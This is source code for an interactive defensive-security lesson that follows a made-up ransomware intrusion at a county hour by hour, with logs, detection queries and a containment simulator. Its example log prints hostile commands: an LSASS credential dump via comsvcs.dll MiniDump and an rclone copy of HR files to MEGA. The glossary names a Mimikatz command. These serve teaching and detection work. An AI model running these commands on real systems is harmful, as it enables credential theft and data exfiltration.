// How an intrusion unfolds, hour by hour: a made-up ransomware intrusion at Alder County, built from documented attacker behavior.
LESSON({
  id: 'intrusion',
  track: 'start',
  title: 'How an intrusion unfolds, hour by hour',
  minutes: 35,
  card: 'Follow one made-up but realistic ransomware attack on a county, hour by hour, and see where each defense would have stopped it.',
  summary: 'A stolen VPN password becomes a county-wide ransomware outage in 52 hours. Every step is built from documented attacker behavior and shown as the logs a defender would see.',
  keyPoints: [
    'A typical ransomware intrusion is a chain of ordinary steps: log in with a stolen password, explore, steal an administrator\'s credentials, take over the domain, copy data out, destroy backups, then encrypt; most steps use tools that IT staff also use[^akira].',
    'Attackers move fast: in Sophos\'s 2025 cases the median [[dwell]] was 3 days, and attackers went after [[ad]] a median 3.4 hours after getting in[^sophos].',
    '[[mfa|MFA]] on remote access stops logins with stolen passwords, the leading root cause in Sophos\'s 2025 cases, though not exploits of the gateway itself; most other defenses only raise an alarm that someone must act on in time[^sophos].',
    'Every stage leaves evidence (VPN logs, Windows events such as 4624, 4662, 4720, 7045 and 1102, firewall volumes), but only in logs that were switched on and copied off the machine before the attacker clears them[^ms4624][^ms4662][^jpcert][^mscmd].',
    'Detections written for behavior ([[ttp|TTPs]]), such as "a process read LSASS memory", cost the attacker far more to evade than blocklists of IP addresses or file hashes[^pyramid].',
  ],
  defs: {
    vpn: ['VPN', 'remote access', 'A virtual private network gateway: the device that lets staff connect to the county network from home. Anyone with a valid password can log in through it too, unless it also requires MFA. Example: Alder County\'s Cisco gateway asa01.'],
    alder: ['Alder County', 'example', 'A made-up California county with 2,400 employees, courts, a sheriff and an elections office, used as the running example in this course.'],
    infostealer: ['infostealer', 'kind of malware', 'Malware that copies saved passwords, browser cookies and other secrets from a computer and sends them to a criminal, who sells them in bulk. Example: a pirated program that also uploads every password saved in the browser.'],
    lsass: ['LSASS', 'Windows process', 'The Local Security Authority Subsystem Service (lsass.exe): the Windows process that checks sign-ins and keeps the credentials of signed-in users in memory. Whoever can read its memory gets those credentials.'],
    dc: ['domain controller', 'server', 'A Windows server that runs Active Directory: it holds every account and password hash in the domain and approves sign-ins. Example: Alder County\'s DC01 and DC02.'],
    ad: ['Active Directory', 'directory service', 'Microsoft\'s system for the accounts, groups, computers and policies of a Windows network (a "domain"). Whoever controls it controls every Windows machine in the domain.'],
    domainadmin: ['Domain Admins', 'Windows group', 'The built-in Active Directory group whose members can administer every computer and account in the domain. Attackers aim to join it or to steal a member\'s credentials.'],
    krbtgt: ['krbtgt', 'Windows account', 'The hidden Active Directory account whose password hash signs every Kerberos ticket in the domain. An attacker who has that hash can forge tickets for any account, so responders reset its password twice.'],
    dcsync: ['DCSync', 'attack technique', 'Pretending to be a domain controller and asking a real one to replicate account data, which returns password hashes. It needs replication rights, which Domain Admins have. ATT&CK T1003.006.'],
    hash: ['password hash', 'credential', 'A fixed-length fingerprint computed from a password; Windows stores and checks hashes instead of passwords. With NTLM a stolen hash can be used to sign in without knowing the password (pass-the-hash).'],
    ntlm: ['NTLM', 'protocol', 'An older Windows sign-in protocol, still enabled in most domains, that proves identity with a password hash. Because the hash itself is the proof, a stolen hash works like the password.'],
    rdp: ['RDP', 'protocol', 'Remote Desktop Protocol: shows a Windows machine\'s screen on another computer, usually over TCP port 3389. IT staff use it daily, and so do attackers who hold a password.'],
    psexec: ['PsExec', 'admin tool', 'A free Microsoft Sysinternals tool that runs a program on another Windows machine by installing a temporary service named PSEXESVC. Administrators and ransomware groups both use it.'],
    rclone: ['rclone', 'file-copy tool', 'A free command-line program that copies files to and from cloud storage services such as MEGA, Google Drive or Amazon S3. Ransomware groups use it to copy stolen files out quickly.'],
    mega: ['MEGA', 'cloud storage service', 'A commercial file storage service on the internet. Several ransomware groups have copied stolen data to MEGA accounts with rclone.'],
    gib: ['GiB', 'unit', 'Gibibyte: 1,024 MiB, or 1,073,741,824 bytes, about 7% more than a gigabyte (GB). rclone states sizes and speed limits in these binary units (KiB, MiB, GiB).'],
    anydesk: ['AnyDesk', 'remote access tool', 'Commercial remote-support software that lets someone control a computer over the internet through AnyDesk\'s own servers. Attackers install it as a back door that keeps working when the VPN is shut.'],
    impacket: ['Impacket', 'attack toolkit', 'A free collection of Python programs that speak Windows network protocols. Its tools (secretsdump, wmiexec, psexec.py) let an attacker run DCSync or remote commands from any machine.'],
    mimikatz: ['Mimikatz', 'attack tool', 'A free program that extracts passwords, hashes and Kerberos tickets from Windows memory or from an LSASS dump file. Example command: sekurlsa::logonpasswords.'],
    utc: ['UTC', 'time standard', 'Coordinated Universal Time: the time zone logs should use so events from different machines line up. California is UTC−8 in winter (PST) and UTC−7 in summer (PDT).'],
    kql: ['KQL', 'query language', 'Kusto Query Language: the language for searching logs in Microsoft Sentinel and Defender. A query pipes a table through steps such as where, join and summarize.'],
    sigma: ['Sigma', 'detection format', 'An open, vendor-neutral YAML format for writing a log detection once and converting it to the query language of any SIEM. Example: a rule that matches a command line containing "comsvcs" and "MiniDump".'],
    diamond: ['Diamond Model', 'framework', 'A model that describes every intrusion event by four connected parts: adversary, capability, infrastructure and victim. Knowing one part lets an analyst search for the others ("pivoting").'],
    pyramid: ['Pyramid of Pain', 'framework', 'David Bianco\'s 2013 ranking of indicators by how much it hurts an attacker when defenders detect them: hash values at the bottom (trivial to change), TTPs at the top (tough).'],
    ipaddr: ['IP address', 'network address', 'The number that identifies a machine on a network, such as 203.0.113.77 on the internet or 10.20.250.14 inside the county. Attackers can rent new internet addresses in minutes.'],
    eventid: ['Windows event ID', 'log record', 'The number that identifies a kind of record in a Windows event log. Examples: 4624 (successful sign-in), 4688 (process started), 7045 (service installed), 1102 (Security log cleared).'],
    shadow: ['shadow copy', 'Windows feature', 'A point-in-time snapshot of a Windows disk (Volume Shadow Copy) from which files can be restored. Ransomware deletes shadow copies with vssadmin so victims cannot roll back.'],
    edge: ['edge device', 'network device', 'A device on the network boundary that the internet can reach: a VPN gateway, a firewall, a remote access appliance. Many cannot run EDR, so a backdoor on one is hard to see.'],
    dwell: ['dwell time', 'metric', 'The time from an attacker\'s first access to the moment the victim detects them. Shorter dwell time leaves the attacker less time to do damage.'],
    lsaprot: ['LSA protection', 'Windows setting', 'A Windows setting (RunAsPPL) that runs LSASS as a protected process, so ordinary processes, even ones started by an administrator, cannot read its memory.'],
    kerberos: ['Kerberos', 'protocol', 'The main sign-in protocol of a Windows domain: a domain controller issues tickets that prove a user\'s identity to other servers. The tickets are signed with the key of the krbtgt account.'],
    localadmin: ['local administrator', 'Windows privilege', 'An account in a computer\'s own Administrators group. It can install software and read any process\'s memory on that one computer, including LSASS.'],
  },
  sources: {
    akira: { t: '#StopRansomware: Akira Ransomware (AA24-109A)', by: 'CISA, FBI and partners', d: '2025-11-13', u: 'https://www.cisa.gov/news-events/cybersecurity-advisories/aa24-109a' },
    sophos: { t: 'Nowhere, man: The 2026 Active Adversary Report', by: 'Sophos', d: '2026-02-24', u: 'https://www.sophos.com/en-us/blog/2026-sophos-active-adversary-report' },
    mtrends: { t: 'M-Trends 2026, Executive Edition', by: 'Google Threat Intelligence (Mandiant)', d: '2026-03-23', u: 'https://services.google.com/fh/files/misc/m-trends-2026-executive-edition-en.pdf' },
    mtblog: { t: 'M-Trends 2026: Data, Insights, and Strategies From the Frontlines', by: 'Google Cloud (Jurgen Kutscher)', d: '2026-03-23', u: 'https://cloud.google.com/blog/topics/threat-intelligence/m-trends-2026' },
    dbir: { t: '2026 Data Breach Investigations Report', by: 'Verizon', d: '2026-05-19', u: 'https://www.verizon.com/business/resources/Te3f/reports/2026-dbir-data-breach-investigations-report.pdf' },
    asa: { t: 'Cisco Secure Firewall ASA Series Syslog Messages 101001 to 199021', by: 'Cisco', d: '2026-11-26', u: 'https://www.cisco.com/c/en/us/td/docs/security/asa/syslog/asa-syslog/syslog-messages-101001-to-199021.html' },
    asa722: { t: 'Cisco Secure Firewall ASA Series Syslog Messages 722001 to 776020', by: 'Cisco', d: '2026-11-26', u: 'https://www.cisco.com/c/en/us/td/docs/security/asa/syslog/asa-syslog/syslog-messages-722001-to-776020.html' },
    ms4624: { t: '4624(S): An account was successfully logged on', by: 'Microsoft Learn', u: 'https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4624' },
    ms4662: { t: '4662(S, F): An operation was performed on an object', by: 'Microsoft Learn', d: '2021-09-07', u: 'https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4662' },
    msrepl: { t: 'DS-Replication-Get-Changes-All extended right', by: 'Microsoft Learn', u: 'https://learn.microsoft.com/en-us/windows/win32/adschema/r-ds-replication-get-changes-all' },
    mscmd: { t: 'Command line process auditing', by: 'Microsoft Learn', d: '2025-05-12', u: 'https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/component-updates/command-line-process-auditing' },
    mslsa: { t: 'Configure added LSA protection', by: 'Microsoft Learn', d: '2025-03-26', u: 'https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection' },
    jpcert: { t: 'Detecting Lateral Movement through Tracking Event Logs', by: 'JPCERT/CC', d: '2017-06-12', u: 'https://www.jpcert.or.jp/english/pub/sr/20170612ac-ir_research_en.pdf' },
    srguide: { t: '#StopRansomware Guide', by: 'CISA, FBI, NSA and MS-ISAC', d: '2023-10', u: 'https://www.cisa.gov/stopransomware/ransomware-guide' },
    t1003: { t: 'OS Credential Dumping: LSASS Memory (T1003.001)', by: 'MITRE ATT&CK', u: 'https://attack.mitre.org/techniques/T1003/001/' },
    attackv: { t: 'Enterprise Tactics (ATT&CK v20)', by: 'MITRE ATT&CK', d: '2026-10-13', u: 'https://attack.mitre.org/tactics/enterprise/' },
    attackupd: { t: 'ATT&CK v19 release notes', by: 'MITRE ATT&CK', d: '2026-04-28', u: 'https://attack.mitre.org/resources/updates/updates-april-2026/' },
    rclone: { t: 'Global Flags', by: 'rclone', u: 'https://rclone.org/flags/' },
    lmkc: { t: 'Intelligence-Driven Computer Network Defense Informed by Analysis of Adversary Campaigns and Intrusion Kill Chains', by: 'Hutchins, Cloppert and Amin, Lockheed Martin', d: '2011', u: 'https://www.lockheedmartin.com/content/dam/lockheed-martin/rms/documents/cyber/LM-White-Paper-Intel-Driven-Defense.pdf' },
    diamond: { t: 'The Diamond Model of Intrusion Analysis', by: 'Caltagirone, Pendergast and Betz', d: '2013-07', u: 'https://www.activeresponse.org/wp-content/uploads/2013/07/diamond.pdf' },
    pyramid: { t: 'The Pyramid of Pain', by: 'David J. Bianco', d: '2013-03-01', u: 'https://detect-respond.blogspot.com/2013/03/the-pyramid-of-pain.html' },
  },
  build(ch, st, q) {
    // ------------------------------------------------------------ the case, stage by stage (hours after the VPN login, Fri 18:04 PST = 02:04Z)
    const STG = [
      { h: 0, t: 'Fri 18:04', s: 'log in', box: 'Log in to the VPN', d: 'mfa', dl: 'MFA on VPN' },
      { h: 0.5, t: 'Fri 18:34', s: 'explore', box: 'Explore the network' },
      { h: 3.5, t: 'Fri 21:34', s: 'dump a password hash', box: 'Dump an admin\'s hash', d: 'edr', dl: 'EDR alarm' },
      { h: 4, t: 'Fri 22:04', s: 'take over the domain', box: 'Take over the domain', d: 'da', dl: 'New-admin alarm' },
      { h: 6, t: 'Sat 00:04', s: 'spread', box: 'Spread to 40 servers' },
      { h: 26, t: 'Sat 20:04', s: 'copy data out', box: 'Copy 380 GiB out', d: 'up', dl: 'Upload alarm' },
      { h: 40, t: 'Sun 10:04', s: 'disable defenses', box: 'Disable EDR, delete backups', d: 'bk', dl: 'Isolated backups' },
      { h: 52, t: 'Sun 22:04', s: 'encrypt', box: 'Encrypt every server' },
    ];
    const ALARM = [['edr', 3.5, 'edr'], ['da', 5, 'new_domain_admin'], ['up', 26, 'large_upload']];

    // the attacker's path (8 frames)
    const PATH = (f) => {
      const A = (n) => (f >= n ? 'acc' : '');
      const enc = f >= 7 ? 'encrypted' : null;
      return Net({
        nodes: {
          atk: { at: [0, 0], icon: 'attacker', label: 'Attacker', sub: '203.0.113.77', cls: 'acc' },
          vpn: { at: [1, 0], icon: 'vpn', label: 'VPN gateway', sub: 'asa01', cls: 'acc' },
          ws: { at: [2, 0], icon: 'desktop', label: 'PKS-WS-114', sub: f === 2 ? 'LSASS dumped' : 'jlee\'s desktop', cls: A(1) },
          mega: { at: [0, 1], icon: 'cloud', label: 'MEGA', sub: 'cloud storage', cls: f >= 5 ? 'acc' : 'off' },
          fs: { at: [1, 1], icon: 'server', label: 'FS01', sub: enc || 'file server', cls: A(4) },
          dc: { at: [2, 1], icon: 'server', label: 'DC01', sub: enc || 'domain controller', cls: A(3) },
          bk: { at: [1, 2], icon: 'db', label: 'BK01', sub: f >= 6 ? 'backups deleted' : 'backup server', cls: A(4) },
          srv: { at: [2, 2], icon: 'server', label: '40 servers', sub: enc || 'courts, sheriff …', cls: A(4) },
        },
        links: [
          { a: 'atk', b: 'vpn', label: 'password', cls: 'acc', pkt: f === 0 ? 0.6 : null },
          f >= 1 && { a: 'vpn', b: 'ws', label: 'RDP', cls: 'acc', pkt: f === 1 ? 0.5 : null },
          f >= 3 && { a: 'ws', b: 'dc', label: 'hash', cls: 'acc', pkt: f === 3 ? 0.5 : null },
          f >= 4 && { a: 'dc', b: 'fs', label: 'PsExec', cls: 'acc', pkt: f === 4 ? 0.5 : null },
          f >= 4 && { a: 'dc', b: 'srv', cls: 'acc', pkt: f === 4 || f === 7 ? 0.5 : null },
          f >= 4 && { a: 'dc', b: 'bk', cls: 'acc', pkt: f === 6 ? 0.5 : null },
          f >= 5 && { a: 'fs', b: 'mega', label: '380 GiB', cls: 'acc', pkt: f === 5 ? 0.5 : null },
        ].filter(Boolean),
        zones: [{ from: [1, 0], to: [2, 2], label: 'county network' }],
      }, { cw: 150, rh: 112 });
    };
    const LOG8 = String.raw`2026-12-12T02:04:51Z asa01 %ASA-6-113039: Group <AnyConnect-Staff> User <jlee> IP <203.0.113.77> AnyConnect parent session started.
2026-12-12T02:21:07Z PKS-WS-114 4624 TargetUserName=jlee LogonType=10 IpAddress=10.20.250.14
2026-12-12T05:34:40Z PKS-WS-114 4688 SubjectUserName=jlee CommandLine="rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Windows\Temp\x.dmp full"
2026-12-12T06:06:03Z DC01 4662 SubjectUserName=adm_rgarcia AccessMask=0x100 Properties={1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}
2026-12-12T08:04:22Z FS01 7045 ServiceName=PSEXESVC ImagePath=%SystemRoot%\PSEXESVC.exe AccountName=LocalSystem
2026-12-13T04:04:10Z FS01 4688 SubjectUserName=itadmin CommandLine="rclone.exe copy \\FS01\HR mega:alder-hr --transfers 16 --max-age 3y -q"
2026-12-13T18:09:45Z BK01 1102 SubjectUserName=itadmin (the audit log was cleared)
2026-12-14T06:04:33Z FS01 4688 SubjectUserSid=S-1-5-18 SubjectUserName=FS01$ NewProcessName=C:\Windows\svc64.exe`;

    // ============================================================ chapter 1
    ch('The whole intrusion in 52 hours');
    st({
      text: 'In this made-up case, built only from techniques seen in real ransomware attacks, one stolen [[vpn]] password becomes a county-wide outage at [[alder]] in 52 hours[^akira].',
      title: 'Alder County, Friday 18:04 to Sunday 22:04 (example)',
      frames: [
        { cap: 'Hour 0 (Fri 18:04): the attacker logs in to the VPN as jlee with a password stolen months earlier. The VPN does not ask for a second factor.', hl: [0], ms: 2600 },
        { cap: 'Hour 0.3: through the VPN the attacker opens a remote desktop session on jlee\'s office desktop, PKS-WS-114, and starts exploring.', hl: [1], ms: 2600 },
        { cap: 'Hour 3.5: jlee is an administrator of her own desktop, so the attacker can copy the memory of [[lsass|LSASS]] and pull out a help-desk administrator\'s password hash.', hl: [2], ms: 2800 },
        { cap: 'Hour 4: with that hash the attacker signs in to the domain controller DC01 and copies every password hash in the domain.', hl: [3], ms: 2600 },
        { cap: 'Hours 6 to 24: as a domain admin the attacker runs commands on 42 servers with [[psexec|PsExec]], including FS01 and the backup server BK01.', hl: [4], ms: 2600 },
        { cap: 'Hours 26 to 35: [[rclone]] copies 380 [[gib|GiB]] of HR and finance files from FS01 to a [[mega|MEGA]] cloud storage account.', hl: [5], ms: 2600 },
        { cap: 'Hour 40: the attacker removes [[edr|EDR]], clears event logs and deletes the backups on BK01.', hl: [6], ms: 2600 },
        { cap: 'Hour 52 (Sun 22:04): an encryptor starts on every server at once. Staff find the ransom notes at 07:00 on Monday.', hl: [7], ms: 3000 },
      ],
      draw: (f) => PATH(f),
      art: { title: 'One record per stage, in UTC (example)', lang: 'log', body: LOG8 },
    });

    st({
      text: 'Containment comes {respond} after the first alarm, or after someone notices without one at hour {notice}; here the attacker is contained at {contain}, and the last stage reached is **{reached}**.',
      title: 'Click a defense to switch it on (example hours)',
      state: { mfa: false, edr: false, da: false, up: false, bk: false, notice: 61, respond: 4 },
      controls: [
        { k: 'notice', type: 'range', min: 0, max: 72, step: 1, label: 'Someone notices without an alarm at hour', fmt: (v) => String(v) },
        { k: 'respond', type: 'range', min: 0, max: 24, step: 1, label: 'Time from alarm to containment', fmt: (v) => v + (v === 1 ? ' hour' : ' hours') },
        { k: 'mfa', type: 'toggle', label: 'MFA on the VPN' },
        { k: 'edr', type: 'toggle', label: 'EDR alarm on LSASS dump (hour 3.5)' },
        { k: 'da', type: 'toggle', label: 'Alarm on new Domain Admin (hour 5)' },
        { k: 'up', type: 'toggle', label: 'Alarm on large uploads (hour 26)' },
        { k: 'bk', type: 'toggle', label: 'Backups on a separate network' },
      ],
      calc: (s) => {
        const al = ALARM.filter(([k]) => s[k]).map(([, h]) => h);
        const ch = Math.min(s.notice, ...al) + s.respond;
        const k = s.mfa ? 0 : STG.filter((g) => g.h < ch).length;
        const gib = Math.min(380, Math.round((ch - 26) * 42.2));
        const outcome = s.mfa ? 'The stolen password fails at the MFA prompt; the only trace is one rejected login.'
          : k === 0 ? 'Contained at the moment of login: disable jlee\'s account and reset her password.'
          : k <= 3 ? 'Contained on one desktop: reset jlee\'s and the help-desk admin\'s passwords and rebuild PKS-WS-114.'
          : k <= 5 ? 'The attacker held domain admin rights: reset every password, krbtgt twice, and check every server for back doors. The cleanup takes weeks, but no data is lost.'
          : k === 6 ? `${gib} GiB of HR and finance files stolen; nothing encrypted.`
          : k === 7 ? `All 380 GiB stolen; EDR removed, logs cleared and ${s.bk ? 'shadow copies' : 'backups'} deleted; nothing encrypted yet.`
          : `Every server encrypted and 380 GiB stolen. ${s.bk ? 'The isolated backups survive: weeks of restoring.' : 'No backups survive: every server is rebuilt from scratch.'}`;
        return { ch, k, contain: s.mfa ? 'hour 0, at the MFA prompt' : 'hour ' + ch, reached: k ? STG[k - 1].s : 'none', outcome,
          pyOut: s.mfa ? 'login refused at the MFA prompt' : `contained at hour ${ch} after: ${k ? STG[k - 1].s : 'nothing'}` };
      },
      cap: 'Outcome: **{outcome}**',
      draw: (f, s) => {
        const W = 456, R = 46, top = 14, tw = 70, bw = 214, px = tw + 8 + bw + 12;
        return Raw(W, top + STG.length * R, (x, y) => {
          let o = '';
          STG.forEach((g, i) => {
            const yy = y + top + i * R, hit = i < s.k;
            o += `<text x="${x}" y="${yy + 20}" font-size="12" class="mono ${hit ? 'accT' : 'dim'}">${g.t}</text>`;
            o += Box(g.box, { w: bw, h: 30, size: 12.5, cls: hit ? 'acc' : 'off' }).d(x + tw + 8, yy);
            if (g.d) o += Pill(`${g.dl}: ${s[g.d] ? 'on' : 'off'}`, { cls: s[g.d] ? 'blu' : 'ghost', size: 11, tog: g.d }).d(x + px, yy + 4);
          });
          const ly = y + top + s.k * R - 8;
          o += `<path d="M${x} ${ly} H${x + W}" class="ln blu" stroke-dasharray="6 4" style="stroke-width:2.5"/>`;
          o += `<text x="${x + W - 2}" y="${ly + 4}" text-anchor="end" font-size="11.5" class="bold bluT halo">${s.mfa ? 'login refused' : 'contained at hour ' + s.ch}</text>`;
          return o;
        });
      },
      art: {
        title: 'The same model in Python (live)',
        lang: 'py',
        body: (s) => {
          const on = ALARM.filter(([k]) => s[k]).map(([, , n]) => `"${n}"`).join(', ');
          return `# hours after the VPN login at which each stage starts (Alder County example)
stages = [(0, "log in"), (0.5, "explore"), (3.5, "dump a password hash"),
          (4, "take over the domain"), (6, "spread"), (26, "copy data out"),
          (40, "disable defenses"), (52, "encrypt")]
alarm_hour = {"edr": 3.5, "new_domain_admin": 5, "large_upload": 26}

mfa = ${s.mfa ? 'True' : 'False'}
alarms_on = [${on}]
notice = ${s.notice}   # hour someone notices without an alarm
respond = ${s.respond}   # hours from the first alarm to containment

if mfa:
    print("login refused at the MFA prompt")
else:
    contain = min([notice] + [alarm_hour[a] for a in alarms_on]) + respond
    reached = [name for hour, name in stages if hour < contain]
    print("contained at hour", contain, "after:", reached[-1] if reached else "nothing")
# prints: ${s.pyOut}`;
        },
        hl: [6, 7, 8, 9, 17],
      },
      note: 'A simplification: real attackers who hit a blocked step try another way, and real response is rarely one clean moment. The hours are the example\'s, not a measurement.',
    });

    const EV = [
      ['Log in', 'VPN log: 113039 from 203.0.113.77', ['vpnL'], 'the login'],
      ['Explore', '4688: nltest, AdFind command lines', ['cmdL', 'edrL'], 'the exploring'],
      ['Dump a hash', '4688: rundll32 … MiniDump', ['cmdL', 'edrL'], 'the hash dump'],
      ['Take the domain', 'DC01: 4624, 4662, 4720, 4728', ['dcL'], 'the domain takeover'],
      ['Spread', '7045 PSEXESVC on 42 servers', ['srvL', 'edrL'], 'the spread to servers'],
      ['Copy data out', '42 GiB an hour to MEGA', ['fwL', 'edrL'], 'the upload'],
      ['Disable, delete', '1102 log cleared; sensors go silent', ['srvL', 'edrL'], 'the attack on defenses and backups'],
      ['Encrypt', 'Ransom notes on every server', [], 'the encryption'],
    ];
    const seen = (s, e) => !e[2].length || e[2].some((k) => s[k]);
    st({
      text: 'Each stage leaves evidence only in logs that were switched on and copied off the machine before hour 40, when the attacker clears them: with the logs chosen here, {seen} of the 8 stages are visible[^mscmd][^sophos].',
      title: 'What Alder County could reconstruct, by stage',
      state: { vpnL: true, dcL: true, cmdL: false, srvL: false, edrL: false, fwL: false },
      controls: [
        { k: 'vpnL', type: 'toggle', label: 'VPN logs kept 90 days' },
        { k: 'dcL', type: 'toggle', label: 'Domain controller Security logs' },
        { k: 'cmdL', type: 'toggle', label: 'Command lines in 4688 (off by default)' },
        { k: 'srvL', type: 'toggle', label: 'Server event logs copied to a SIEM' },
        { k: 'edrL', type: 'toggle', label: 'EDR on every server' },
        { k: 'fwL', type: 'toggle', label: 'Firewall logs kept 90 days' },
      ],
      calc: (s) => {
        const miss = EV.filter((e) => !seen(s, e)).map((e) => e[3]);
        return { seen: EV.length - miss.length, blind: miss.length ? 'Blind spots: ' + miss.join(', ') + '.' : 'Every stage is visible, so the story can be rebuilt end to end.' };
      },
      cap: '{blind} Missing logs were the second most common contributing problem in Sophos\'s 2025 cases, and losses to short retention doubled from the year before, mostly at firewalls that kept 7 days of logs by default, or even 24 hours[^sophos].',
      draw: (f, s) => Table([['Stage', 'Evidence', 'Seen?'], ...EV.map((e) => [e[0], e[1], seen(s, e) ? 'yes' : 'no'])], { colW: [116, 254, 56], hi: Object.fromEntries(EV.map((e, i) => [i + 1, seen(s, e) ? 'blu' : ''])) }),
      art: { title: 'Turn on command lines in 4688 (run as administrator; across a domain, set by Group Policy)', lang: 'sh', body: String.raw`auditpol /set /subcategory:"Process Creation" /success:enable
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit" /v ProcessCreationIncludeCmdLine_Enabled /t REG_DWORD /d 1 /f` },
    });

    st({
      text: 'Real attackers move at about the Alder pace: across Sophos\'s 661 cases from 2025 the median [[dwell]] was 3 days, and attackers went after [[ad]] a median 3.4 hours after getting in[^sophos].',
      state: { set: 'dwell' },
      controls: [{ k: 'set', type: 'choice', label: 'Show', options: [['dwell', 'Dwell time'], ['hours', 'Off-hours attacks']] }],
      cap: (s) => s.set === 'dwell'
        ? 'Mandiant\'s higher median includes espionage cases, whose median dwell time was 122 days[^mtrends]; Sophos\'s cases are mostly organizations with fewer than 1,000 employees[^sophos].'
        : 'Share of Sophos\'s 2025 cases in which the step happened outside business hours (08:00 to 18:00, Monday to Friday, local time)[^sophos].',
      draw: (f, s) => s.set === 'dwell'
        ? Bars([
          { label: 'Alder County (example)', v: 2.5, text: '2.5 days', cls: 'acc' },
          { label: 'Sophos, MDR cases', v: 2, text: '2 days' },
          { label: 'Sophos, all cases', v: 3, text: '3 days' },
          { label: 'Sophos, IR cases', v: 5, text: '5 days' },
          { label: 'Mandiant, all cases', v: 14, text: '14 days', cls: 'blu' },
        ], { width: 220, max: 14, title: 'Median days from first access to detection' })
        : Bars([
          { label: 'Ransomware launched', v: 88.1, text: '88%', cls: 'acc' },
          { label: 'Data copied out', v: 78.85, text: '79%' },
        ], { width: 220, max: 100, title: 'Share of cases outside business hours' }),
    });

    q({
      q: 'Alder County switches on only the large-upload alarm, and its team needs 12 hours to act on any alarm. What does the attacker get?',
      choices: ['Nothing: the alarm fires before any data leaves', 'All 380 GiB of files, but nothing is encrypted', 'Everything: data stolen, backups deleted, servers encrypted'],
      a: 1,
      why: 'The alarm fires at hour 26 and the team acts at hour 38. The copy ran from hour 26 to 35, so it finished first; the backup deletion at hour 40 and the encryption at hour 52 never happen.',
      hints: ['An alarm does not stop anything by itself; the copy runs while the team gets to it.', '', 'Containment at hour 38 comes before the attacker turns on the backups at hour 40.'],
    });

    // ============================================================ chapter 2
    ch('Hour 0: one password, no second factor');
    st({
      text: 'The password often comes from someone else\'s crime: Verizon found that 73% of ransomware victims had an [[infostealer]] infection or credential leak in the year before they were named as victims, and that 44% of [[iab|access-broker]] offers with a known connection type were for [[vpn]] access[^dbir].',
      title: 'How jlee\'s VPN password reached the attacker (example)',
      frames: [
        { cap: 'Months earlier: jlee\'s home computer runs an infostealer hidden in a pirated program. It copies every password saved in her browser, including the county VPN password (T1555.003).', hl: [0, 1, 2, 3], ms: 3000 },
        { cap: 'The stolen passwords are sold in bulk on a criminal market, one log file per infected computer.', hl: [0, 1, 2], ms: 2400 },
        { cap: 'An access broker tests the VPN login and sells it to a ransomware affiliate (T1650, Acquire Access).', hl: [0, 1, 2], ms: 2400 },
        { cap: 'Friday 18:04: the affiliate logs in to Alder County\'s VPN as jlee (T1133, External Remote Services; T1078.002, Domain Accounts).', hl: [0, 1], ms: 2800 },
      ],
      draw: (f) => Seq([['Home PC', 'h', 'laptop'], ['Market', 'm', 'money'], ['Attacker', 'a', 'attacker'], ['Alder VPN', 'v', 'vpn']], [
        { a: 0, self: 'infostealer', left: false },
        { a: 0, b: 1, label: 'passwords' },
        { a: 1, b: 2, label: 'VPN login' },
        { a: 2, b: 3, label: 'jlee + pw' },
      ], f, { gx: 118, lw: 96 }),
      art: { title: 'Infostealer log, typical layout (example)', lang: 'text', body: 'URL: https://vpn.alder-county.example/\nUsername: jlee\nPassword: ************\nApplication: Chrome\n===============\nURL: https://mail.example.org/\nUsername: jlee.home@example.org\nPassword: ************\nApplication: Chrome' },
    });

    const VPNDAY = [
      ['jlee', '203.0.113.77', '18:04', null],
      ['jlee', '198.51.100.23', '07:58', 1],
      ['tchen', '198.51.100.61', '08:12', 3],
      ['akim', '198.51.100.40', '08:30', 7],
      ['mortiz', '192.0.2.15', '09:02', 12],
      ['bnguyen', '192.0.2.88', '10:15', 45],
    ];
    const flagged = (lb, d) => d == null || d > lb;
    st({
      text: 'A query that compares today\'s [[vpn|VPN]] logins with the addresses each user had in the previous {lookback} flags the attacker\'s login, along with {fps} that a person must check.',
      title: 'Friday\'s VPN logins (example)',
      state: { lookback: 14 },
      controls: [{ k: 'lookback', type: 'range', min: 2, max: 30, step: 1, label: 'Baseline length', fmt: (v) => v + ' days' }],
      calc: (s) => { const n = VPNDAY.filter((r) => flagged(s.lookback, r[3])).length - 1; return { fps: n === 1 ? '1 normal login' : n + ' normal logins' }; },
      cap: 'bnguyen is back from six weeks of leave: no baseline length clears every innocent login, so a person still has to call and check.',
      draw: (f, s) => Table([['User', 'Source IP', 'Time', 'Seen before', 'Flag'], ...VPNDAY.map((r) => [r[0], { s: r[1], mono: true }, r[2], r[3] == null ? 'never' : r[3] + (r[3] === 1 ? ' day ago' : ' days ago'), flagged(s.lookback, r[3]) ? 'check' : ''])],
        { colW: [72, 112, 52, 104, 56], hi: Object.fromEntries(VPNDAY.map((r, i) => [i + 1, flagged(s.lookback, r[3]) ? 'acc' : ''])) }),
      art: {
        title: 'KQL for Microsoft Sentinel, over Cisco ASA syslog',
        lang: 'kql',
        body: (s) => `let lookback = ${s.lookback}d;
let vpn = Syslog
    | where SyslogMessage has "%ASA-6-113039"
    | parse SyslogMessage with * "User <" User "> IP <" SrcIP ">" *;
let known = vpn
    | where TimeGenerated between (ago(lookback) .. ago(1d))
    | distinct User, SrcIP;
vpn
| where TimeGenerated > ago(1d)
| join kind=leftanti known on User, SrcIP
| project TimeGenerated, User, SrcIP`,
        hl: [0],
      },
    });

    st({
      text: 'With [[mfa]] on the [[vpn|VPN]], the stolen password gets the attacker only as far as a prompt on jlee\'s phone, which she never approves, so the attack ends at hour 0[^asa][^asa722].',
      title: 'The same login, with and without a second factor',
      state: { mfa: false },
      controls: [{ k: 'mfa', type: 'toggle', label: 'Require MFA on the VPN' }],
      cap: (s) => (s.mfa ? 'The gateway logs one rejected login (113005). Watch for repeats: an attacker may keep sending prompts until someone approves one by mistake.' : 'The gateway logs a normal-looking session: 113004 (password accepted), 113039 (session started) and 722051 (inside address 10.20.250.14 assigned).'),
      draw: (f, s) => Seq([['Attacker', 'a', 'attacker'], ['VPN', 'v', 'vpn'], ['Login server', 'r', 'server'], ['jlee\'s phone', 'p', 'phone']], s.mfa ? [
